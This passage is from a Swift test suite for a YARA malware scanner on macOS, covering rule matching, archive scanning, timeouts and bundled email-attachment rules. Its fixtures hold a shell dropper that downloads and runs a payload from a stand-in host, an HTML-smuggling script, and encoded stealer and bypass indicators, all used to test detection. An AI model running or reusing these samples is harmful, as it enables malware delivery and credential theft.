        field(148, 6, String(format: "%06o", header.reduce(0) { $0 + Int($1) })); header[154] = 0
        return header + body + Data(repeating: 0, count: (512 - body.count % 512) % 512)
    }

    private func issue168Source() throws -> Data {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        return try Data(contentsOf: root.appendingPathComponent("Rules/community/macos_stealers.yar"))
    }

    /// Inert strings only; no script, credential read or network command runs.
    private func issue168Payload() -> Data {
        // Encode inert fixture bytes so the test binary is not itself a heuristic fixture.
        return Data(base64Encoded: "d2l0aCBoaWRkZW4gYW5zd2VyCkFwcGxpY2F0aW9uIFN1cHBvcnQvRXhvZHVzCkVsZWN0cnVtL3dhbGxldHMKQ29pbm9taQpOb3RlU3RvcmUuc3FsaXRlCmN1cmwgLVggUE9TVA==")!
    }

    func testIssue168StandaloneAndMixedPayloadsStayDetected() throws {
        let source = try issue168Source()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        let payload = issue168Payload()
        for (index, data) in [payload, source + payload, payload + source,
                              source + payload + source].enumerated() {
            let matches = try engine.scanDataBlocking(data, reportingPath: "synthetic-mixed-\(index)")
            XCTAssertTrue(matches.contains { $0.ruleName == "macos_stealer_credential_harvest" })
        }
    }

    func testIssue168MixedTarMemberStaysDetected() throws {
        let source = try issue168Source()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        // A tiny regular-file ustar builder, entirely in memory. No extraction.
        func member(_ name: String, _ body: Data) -> Data {
            var h = Data(repeating: 0, count: 512)
            func field(_ offset: Int, _ width: Int, _ value: String) {
                let b = Data(value.utf8.prefix(width)); h.replaceSubrange(offset..<(offset + b.count), with: b)
            }
            field(0,100,name); field(100,8,"0000644"); field(108,8,"0000000"); field(116,8,"0000000")
            field(124,12,String(format: "%011o", body.count)); field(136,12,"00000000000")
            h.replaceSubrange(148..<156, with: Data(repeating: 32,count: 8))
            field(156,1,"0"); field(257,6,"ustar"); field(263,2,"00")
            let sum = h.reduce(0) { $0 + Int($1) }; field(148,6,String(format: "%06o",sum)); h[154] = 0
            return h + body + Data(repeating: 0,count: (512 - body.count % 512) % 512)
        }
        let benign = member("reference.txt",source) + Data(repeating: 0,count: 1024)
        let mixed = member("reference.txt",source) + member("payload.txt",issue168Payload()) + Data(repeating: 0,count: 1024)
        XCTAssertFalse(try engine.scanDataBlocking(benign, reportingPath: "synthetic-unknown-extension")
            .contains { $0.ruleName == "macos_stealer_credential_harvest" })
        XCTAssertTrue(try engine.scanDataBlocking(mixed, reportingPath: "synthetic-mixed-archive")
            .contains { $0.ruleName == "macos_stealer_credential_harvest" })
    }

    func testIssue168UnknownSourceAndOtherSignaturesRemainVisible() throws {
        let source = try issue168Source()
        var modified = source; modified[0] = 32
        let signature = """
        rule independent_source_signature {
            meta:
                class = "signature"
                severity = "HIGH"
            strings:
                $s = "credential-access behaviour"
            condition:
                $s
        }
        """
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self) + "\n" + signature)
        let unknown = try engine.scanDataBlocking(modified, reportingPath: "synthetic-modified-source")
        XCTAssertTrue(unknown.contains { $0.ruleName == "macos_stealer_credential_harvest" })
        let known = try engine.scanDataBlocking(source, reportingPath: "synthetic-known-source")
        XCTAssertTrue(known.contains { $0.ruleName == "independent_source_signature" })
        let signatureMatch = YARAMatch(ruleName: "macos_stealer_credential_harvest", tags: [],
                                     filePath: "synthetic", metadata: ["class":"signature"])
        XCTAssertFalse(KnownYARASourceEvidence.isAffected(signatureMatch))
    }

    func testIssue168MaskingBoundsAndUnrelatedBytes() throws {
        let source = try issue168Source()
        XCTAssertNil(KnownYARASourceEvidence.maskedCopy(Data("ordinary text".utf8)))
        let prefix = Data("before".utf8), suffix = Data("after".utf8)
        let masked = try XCTUnwrap(KnownYARASourceEvidence.maskedCopy(prefix + source + suffix))
        XCTAssertEqual(masked.count, prefix.count + source.count + suffix.count)
        XCTAssertEqual(masked.prefix(prefix.count),prefix)
        XCTAssertEqual(masked.suffix(suffix.count),suffix)
        XCTAssertTrue(masked[prefix.count..<(prefix.count + source.count)].allSatisfy { $0 == 0 })
        var copies = Data()
        for _ in 0...KnownYARASourceEvidence.maximumCopies { copies.append(source) }
        XCTAssertNil(KnownYARASourceEvidence.maskedCopy(copies))
        var oversized = Data(repeating: 0, count: KnownYARASourceEvidence.maximumBytes + 1)
        oversized.replaceSubrange(0..<source.count,with: source)
        XCTAssertNil(KnownYARASourceEvidence.maskedCopy(oversized))
        let marker = Data("// Nick YARA Rules — macOS credential-access behaviour\n".utf8)
        var flooded = Data()
        for _ in 0...KnownYARASourceEvidence.maximumCandidates { flooded.append(marker) }
        flooded.append(source)
        XCTAssertNil(KnownYARASourceEvidence.maskedCopy(flooded))
    }

    func testIssue168FileAndMemoryPathsAgreeForKnownSource() async throws {
        let source = try issue168Source()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        let path = tmpDir.appendingPathComponent("ordinary-name.txt")
        try source.write(to: path)
        let file = try await engine.scanFile(at: path.path)
        let memory = try engine.scanDataBlocking(source, reportingPath: path.path)
        XCTAssertEqual(file, memory)
        XCTAssertFalse(file.contains { $0.ruleName == "macos_stealer_credential_harvest" })
    }

    func testOpenedFileUsesCapturedObjectAfterNameIsReplaced() throws {
        let engine = try makeEngine(rule: """
            rule test_content { strings: $s = "FIRST_OBJECT" condition: $s }
            """)
        let target = tmpDir.appendingPathComponent("capture")
        let original = Data(String(repeating: "FIRST_OBJECT ", count: 450).utf8)
        try original.write(to: target)
        let opened = try FileHandle(forReadingFrom: target)
        defer { try? opened.close() }
        try Data(repeating: 65, count: original.count).write(to: target, options: .atomic)
        XCTAssertEqual(try engine.scanOpenedFile(opened, reportingPath: target.path).map(\.ruleName), ["test_content"])
        XCTAssertTrue(try engine.scanFileBlocking(at: target.path).isEmpty)
    }

    // MARK: - Test 1: /bin/ls produces zero matches

    /// Verifies that a rule targeting a distinctive test pattern does NOT fire on
    /// `/bin/ls`, which is a standard macOS system binary with no such pattern.
    func test_scanBinLs_producesZeroMatches() async throws {
        let engine = try makeEngine(rule: """
            rule TestPatternNotInBinLs {
                meta:
                    description = "Integration test rule — should not match /bin/ls"
                strings:
                    $pat = { DE AD BE EF CA FE BA BE 00 11 22 33 44 55 66 77 }
                condition:
                    $pat
            }
            """)

        let path = "/bin/ls"
        // /bin/ls must exist; if it doesn't, skip gracefully.
        guard FileManager.default.fileExists(atPath: path) else {
            throw XCTSkip("/bin/ls not found on this system")
        }

        let matches = try await engine.scanFile(at: path)
        XCTAssertTrue(
            matches.isEmpty,
            "Expected zero matches on /bin/ls, got: \(matches.map(\.ruleName))"
        )
    }

    // MARK: - Test 2: Crafted fixture file produces exactly one match

    /// Writes a file containing a known 8-byte signature and verifies that the
    /// YARA rule fires exactly once, with the correct rule name and tag.
    func test_craftedFile_producesMatch() async throws {
        // The signature bytes we will embed in the test file.
        let signature: [UInt8] = [0x4E, 0x49, 0x43, 0x4B, 0x54, 0x45, 0x53, 0x54]  // "NICKTEST"

        // Write the fixture binary with preamble + signature + padding.
        var payload = Data(repeating: 0xAA, count: 64)
        payload.append(contentsOf: signature)
        payload.append(contentsOf: [UInt8](repeating: 0xBB, count: 64))
        let fixtureURL = tmpDir.appendingPathComponent("fixture.bin")
        try payload.write(to: fixtureURL)

        let engine = try makeEngine(rule: """
            rule NickTestSignature : test malware_family {
                meta:
                    description = "Integration test — NICKTEST signature"
                    author      = "Nick test suite"
                strings:
                    $sig = { 4E 49 43 4B 54 45 53 54 }
                condition:
                    $sig
            }
            """)

        let matches = try await engine.scanFile(at: fixtureURL.path)
        XCTAssertEqual(matches.count, 1, "Expected exactly one match")

        guard let match = matches.first else {
            return XCTFail("No match returned from crafted fixture")
        }
        XCTAssertEqual(match.ruleName, "NickTestSignature")
        XCTAssertTrue(match.tags.contains("test"), "Expected 'test' tag, got \(match.tags)")
        XCTAssertTrue(match.tags.contains("malware_family"), "Expected 'malware_family' tag")
        XCTAssertEqual(match.filePath, fixtureURL.path)
        XCTAssertEqual(match.metadata["description"], "Integration test — NICKTEST signature")
    }

    func testFastScanPreservesCountedStringThresholds() async throws {
        let engine = try makeEngine(rule: """
            rule RepeatedFixtureMarker {
                strings: $marker = "NICK-COUNT-FIXTURE"
                condition: #marker > 20
            }
            """)
        for count in [1, 20, 21, 25] {
            let url = tmpDir.appendingPathComponent("count-\(count).txt")
            try Data(String(repeating: "NICK-COUNT-FIXTURE\n", count: count).utf8).write(to: url)
            let matches = try await engine.scanFile(at: url.path)
            XCTAssertEqual(matches.map(\.ruleName), count > 20 ? ["RepeatedFixtureMarker"] : [])
        }
    }

    func test_launchConstraintsRuleTriggersOnBypassTokenButNotPrivateEntitlementAlone() async throws {
        let bypassToken = String(
            data: Data(base64Encoded: "YW1maV9nZXRfb3V0X29mX215X3dheQ==")!,
            encoding: .utf8
        )!
        let engine = try makeEngine(rule: """
            rule macos_launch_constraints_bypass {
                strings:
                    $lc2 = "\(bypassToken)" ascii
                condition:
                    (uint32(0) == 0xFEEDFACF or uint32(0) == 0xCAFEBABE or uint32(0) == 0xBEBAFECA)
                    and $lc2
            }
            """)
        func machOFixture(_ text: String, name: String) throws -> URL {
            var data = Data([0xCF, 0xFA, 0xED, 0xFE])
            data.append(Data(repeating: 0, count: 60))
            data.append(Data(text.utf8))
            let url = tmpDir.appendingPathComponent(name)
            try data.write(to: url)
            return url
        }
        let positive = try machOFixture(bypassToken, name: "positive-macho")
        let negative = try machOFixture("com.apple.private.amfi", name: "negative-macho")
        let positiveMatches = try await engine.scanFile(at: positive.path)
        let negativeMatches = try await engine.scanFile(at: negative.path)
        XCTAssertEqual(positiveMatches.map(\.ruleName), ["macos_launch_constraints_bypass"])
        XCTAssertTrue(negativeMatches.isEmpty)
    }

    // MARK: - Test 3: Scan of unreadable path throws fileNotReadable

    /// Confirms that scanning a path that does not exist raises the typed error.
    func test_unreadablePath_throwsFileNotReadable() async throws {
        let engine = try makeEngine(rule: """
            rule Dummy { condition: false }
            """)
        let nonExistentPath = tmpDir.appendingPathComponent("does_not_exist.bin").path

        do {
            _ = try await engine.scanFile(at: nonExistentPath)
            XCTFail("Expected YARAError.fileNotReadable to be thrown")
        } catch YARAError.fileNotReadable(let path) {
            XCTAssertEqual(path, nonExistentPath)
        } catch {
            XCTFail("Unexpected error type: \(error)")
        }
    }

    // MARK: - Test 4: Timeout verification

    /// Verifies the per-file timeout mechanism by using YARA's built-in slow-scan
    /// detection. We craft a pathological regex rule that forces catastrophic
    /// backtracking and confirm that the engine throws `YARAError.scanTimeout`
    /// within a reasonable wall-clock budget.
    ///
    /// - Note: If the machine is fast enough that the rule finishes before the
    ///         10 s timeout, we simply verify no crash occurs and the scan
    ///         completes (the test is still useful — it confirms the engine works).
    func test_scanTimeout_isRespected() async throws {
        // Pathological regex: deeply nested quantifiers on a large file trigger
        // YARA's internal slow-scan guard (ERROR_SCAN_TIMEOUT).
        let engine = try makeEngine(rule: """
            rule TimeoutTest {
                strings:
                    // Deeply nested regex designed to trigger catastrophic backtracking.
                    $re = /((a+)+)+b/
                condition:
                    $re
            }
            """)

        // Generate a large file of 'a' characters with no trailing 'b' to
        // maximise backtracking work.
        let largePayload = Data(repeating: UInt8(ascii: "a"), count: 1_000_000)
        let largeFile = tmpDir.appendingPathComponent("large.bin")
        try largePayload.write(to: largeFile)

        let start = Date()
        do {
            let matches = try await engine.scanFile(at: largeFile.path)
            // If no timeout, scan completed — verify we don't crash.
            let elapsed = Date().timeIntervalSince(start)
            XCTAssertLessThan(
                elapsed,
                Double(YARAEngine.perFileScanTimeoutSeconds) + 2.0,
                "Scan took longer than timeout + 2 s grace period"
            )
            // Zero matches expected (no 'b' in file).
            XCTAssertTrue(matches.isEmpty, "Expected no match on all-'a' payload")
        } catch YARAError.scanTimeout(let path) {
            // Timeout fired correctly — this is the expected path on slower machines.
            XCTAssertEqual(path, largeFile.path)
            let elapsed = Date().timeIntervalSince(start)
            XCTAssertLessThanOrEqual(
                elapsed,
                Double(YARAEngine.perFileScanTimeoutSeconds) + 3.0,
                "Timeout took too long to fire (\(elapsed)s)"
            )
        }
    }

    // MARK: - Test 5: reloadRules replaces compiled rule set

    /// Confirms that `reloadRules()` destroys the old rule set and picks up
    /// newly added rule files without reinitialising the engine.
    func test_reloadRules_picksUpNewRules() async throws {
        // Start with a rule that matches "ALPHA".
        let engine = try makeEngine(rule: """
            rule AlphaRule {
                strings: $s = "ALPHA"
                condition: $s
            }
            """, filename: "alpha.yar")

        let alphaFile = tmpDir.appendingPathComponent("alpha.bin")
        try "ALPHA".data(using: .utf8)!.write(to: alphaFile)
        let betaFile = tmpDir.appendingPathComponent("beta.bin")
        try "BETA".data(using: .utf8)!.write(to: betaFile)

        // Before reload: alpha matches, beta does not.
        let beforeAlpha = try await engine.scanFile(at: alphaFile.path)
        let beforeBeta  = try await engine.scanFile(at: betaFile.path)
        XCTAssertFalse(beforeAlpha.isEmpty, "AlphaRule should match ALPHA file")
        XCTAssertTrue(beforeBeta.isEmpty,   "AlphaRule should not match BETA file")

        // Add a second rule that matches "BETA".
        let betaRuleURL = rulesDir.appendingPathComponent("beta.yar")
        try """
            rule BetaRule {
                strings: $s = "BETA"
                condition: $s
            }
            """.write(to: betaRuleURL, atomically: true, encoding: .utf8)

        try engine.reloadRules()

        let afterAlpha = try await engine.scanFile(at: alphaFile.path)
        let afterBeta  = try await engine.scanFile(at: betaFile.path)
        XCTAssertFalse(afterAlpha.isEmpty, "AlphaRule should still match after reload")
        XCTAssertFalse(afterBeta.isEmpty,  "BetaRule should match BETA file after reload")
        XCTAssertEqual(afterBeta.first?.ruleName, "BetaRule")
    }

    // MARK: - Test: invalid rule file does not disable later files

    func test_invalidRuleFileIsSkippedWithoutDroppingLaterFiles() async throws {
        try "rule broken { condition: $undefined }".write(
            to: rulesDir.appendingPathComponent("a_broken.yar"), atomically: true, encoding: .utf8
        )
        try """
            rule later_file_rule { strings: $s = "NICK_LATER_RULE_MARKER" condition: $s }
            """.write(to: rulesDir.appendingPathComponent("z_valid.yar"), atomically: true, encoding: .utf8)
        let target = tmpDir.appendingPathComponent("marker.bin")
        try Data("xx NICK_LATER_RULE_MARKER xx".utf8).write(to: target)

        let engine = try YARAEngine(rulesDirectory: rulesDir.path)
        let matches = try await engine.scanFile(at: target.path)
        XCTAssertEqual(matches.map(\.ruleName), ["later_file_rule"])
    }

    // MARK: - Test: concurrent scans and in-memory scans

    func test_concurrentScansAndMemoryScanAgree() async throws {
        let engine = try makeEngine(rule: """
            rule concurrent_marker { strings: $s = "NICK_CONCURRENT_MARKER" condition: $s }
            """)
        let target = tmpDir.appendingPathComponent("concurrent.bin")
        let data = Data(String(repeating: "a", count: 4096).utf8) + Data("NICK_CONCURRENT_MARKER".utf8)
        try data.write(to: target)

        let counts = try await withThrowingTaskGroup(of: Int.self) { group in
            for _ in 0..<24 {
                group.addTask { try await engine.scanFile(at: target.path).count }
            }
            return try await group.reduce(into: [Int]()) { $0.append($1) }
        }
        XCTAssertEqual(counts, Array(repeating: 1, count: 24))
        XCTAssertEqual(try engine.scanDataBlocking(data, reportingPath: target.path).map(\.ruleName), ["concurrent_marker"])

        // Reloading while scans may still hold the previous rule set is safe.
        try engine.reloadRules()
        let afterReload = try await engine.scanFile(at: target.path)
        XCTAssertEqual(afterReload.count, 1)
    }

    // MARK: - Test 6: bundled Email Guard rules provide offline coverage

    func testDecemberFamilyRefreshRejectsGenericJSONAndRequiresBinaryFormat() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let engine = try YARAEngine(rulesDirectory: root.appendingPathComponent("Rules").path)
        for json in ["{\"date\":\"2026-12-07\",\"filename\":\"report.pdf\"}",
                     "{\"status\": \"0\", \"cmd\": \"31\"}"] {
            XCTAssertTrue(try engine.scanDataBlocking(Data(json.utf8), reportingPath: "synthetic.json").isEmpty)
        }
        // Assemble markers at runtime so this test host does not embed a matched payload.
        let markers = [["macirc", "loader"], ["IrcFramework", "Info"],
                       ["-[Framework", "Loader"], ["download", "Framework:]"]]
            .map { $0.joined() }.joined(separator: "\n")
        let target = "VOLEXITY_Apt_Malware_Macos_Lightspy_Lightloader_Decoded"
        let plain = try engine.scanDataBlocking(Data(markers.utf8), reportingPath: "synthetic-source.txt")
        XCTAssertFalse(plain.contains { $0.ruleName == target })
        let headers: [[UInt8]] = [[0xcf, 0xfa, 0xed, 0xfe], [0xca, 0xfe, 0xba, 0xbe]]
        for header in headers {
            let binary = try engine.scanDataBlocking(Data(header) + Data(markers.utf8), reportingPath: "synthetic-format")
            XCTAssertTrue(binary.contains { $0.ruleName == target })
        }
    }

    func testDecemberFamilyRefreshPreservesSpecificPlistAndReviewOnlyEvidence() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let engine = try YARAEngine(rulesDirectory: root.appendingPathComponent("Rules").path)
        let plist = [["com.apple.update_", "tmp_agent"], ["/Applications/Apple", "Updates/update"],
                     ["<key>RunAt", "Load</key>"]].map { $0.joined() }.joined(separator: "\n")
        let matches = try engine.scanDataBlocking(Data(plist.utf8), reportingPath: "synthetic.plist")
        XCTAssertTrue(matches.contains { $0.ruleName == "VOLEXITY_Apt_Malware_Macos_Lightspy_Plist" })
        let path = ["/diablo/", "dom.txt"].joined()
        let observations = try engine.scanDataBlocking(Data(path.utf8), reportingPath: "synthetic-note.txt")
        let observation = try XCTUnwrap(observations.first { $0.ruleName == "VOLEXITY_Apt_Malware_Macos_Noknok_Stage_1" })
        XCTAssertEqual(observation.metadata["class"], "behavior")
        XCTAssertEqual(observation.metadata["severity"], "MEDIUM")
    }

    func test_bundledEmailGuardRules_detectHighConfidenceDroppers() async throws {
        let projectRoot = URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent()
            .deletingLastPathComponent()
        if projectRoot.path.contains("/Documents/") {
            throw XCTSkip("Bundled-rule source check runs in CI outside macOS protected folders")
        }
        let bundledRules = projectRoot.appendingPathComponent("Rules")
        let engine = try YARAEngine(rulesDirectory: bundledRules.path)
        try engine.reloadRules()

        let shellDropper = tmpDir.appendingPathComponent("invoice.command")
        try """
            #!/bin/zsh
            curl -fsSL https://invalid.example/payload -o /tmp/update
            chmod +x /tmp/update
            """.write(to: shellDropper, atomically: true, encoding: .utf8)

        let htmlSmuggling = tmpDir.appendingPathComponent("statement.html")
        try """
            <script>
            const bytes = Uint8Array.from(atob("AA=="), c => c.charCodeAt(0));
            const payload = new Blob([bytes]);
            const link = document.createElement("a");
            link.href = URL.createObjectURL(payload);
            link.download = "statement.zip";
            </script>
            """.write(to: htmlSmuggling, atomically: true, encoding: .utf8)

        let shellMatches = try await engine.scanFile(at: shellDropper.path)
        let htmlMatches = try await engine.scanFile(at: htmlSmuggling.path)
        XCTAssertTrue(shellMatches.contains { $0.ruleName == "nick_email_shell_dropper" })
        XCTAssertTrue(htmlMatches.contains { $0.ruleName == "nick_email_html_smuggling" })
    }

    func test_bundledEmailGuardRules_doNotFlagOrdinaryAttachments() async throws {
        let projectRoot = URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent()
            .deletingLastPathComponent()
        if projectRoot.path.contains("/Documents/") {
            throw XCTSkip("Bundled-rule source check runs in CI outside macOS protected folders")
        }
        let bundledRules = projectRoot.appendingPathComponent("Rules")
        let engine = try YARAEngine(rulesDirectory: bundledRules.path)
        try engine.reloadRules()

        let benignScript = tmpDir.appendingPathComponent("cleanup.sh")
        try """
            #!/bin/zsh
            echo "Cleaning local cache"
            find "$HOME/Library/Caches/MyApp" -type f -mtime +30 -print
            """.write(to: benignScript, atomically: true, encoding: .utf8)

        let matches = try await engine.scanFile(at: benignScript.path)
        XCTAssertTrue(matches.isEmpty, "Unexpected match: \(matches.map(\.ruleName))")
    }
}
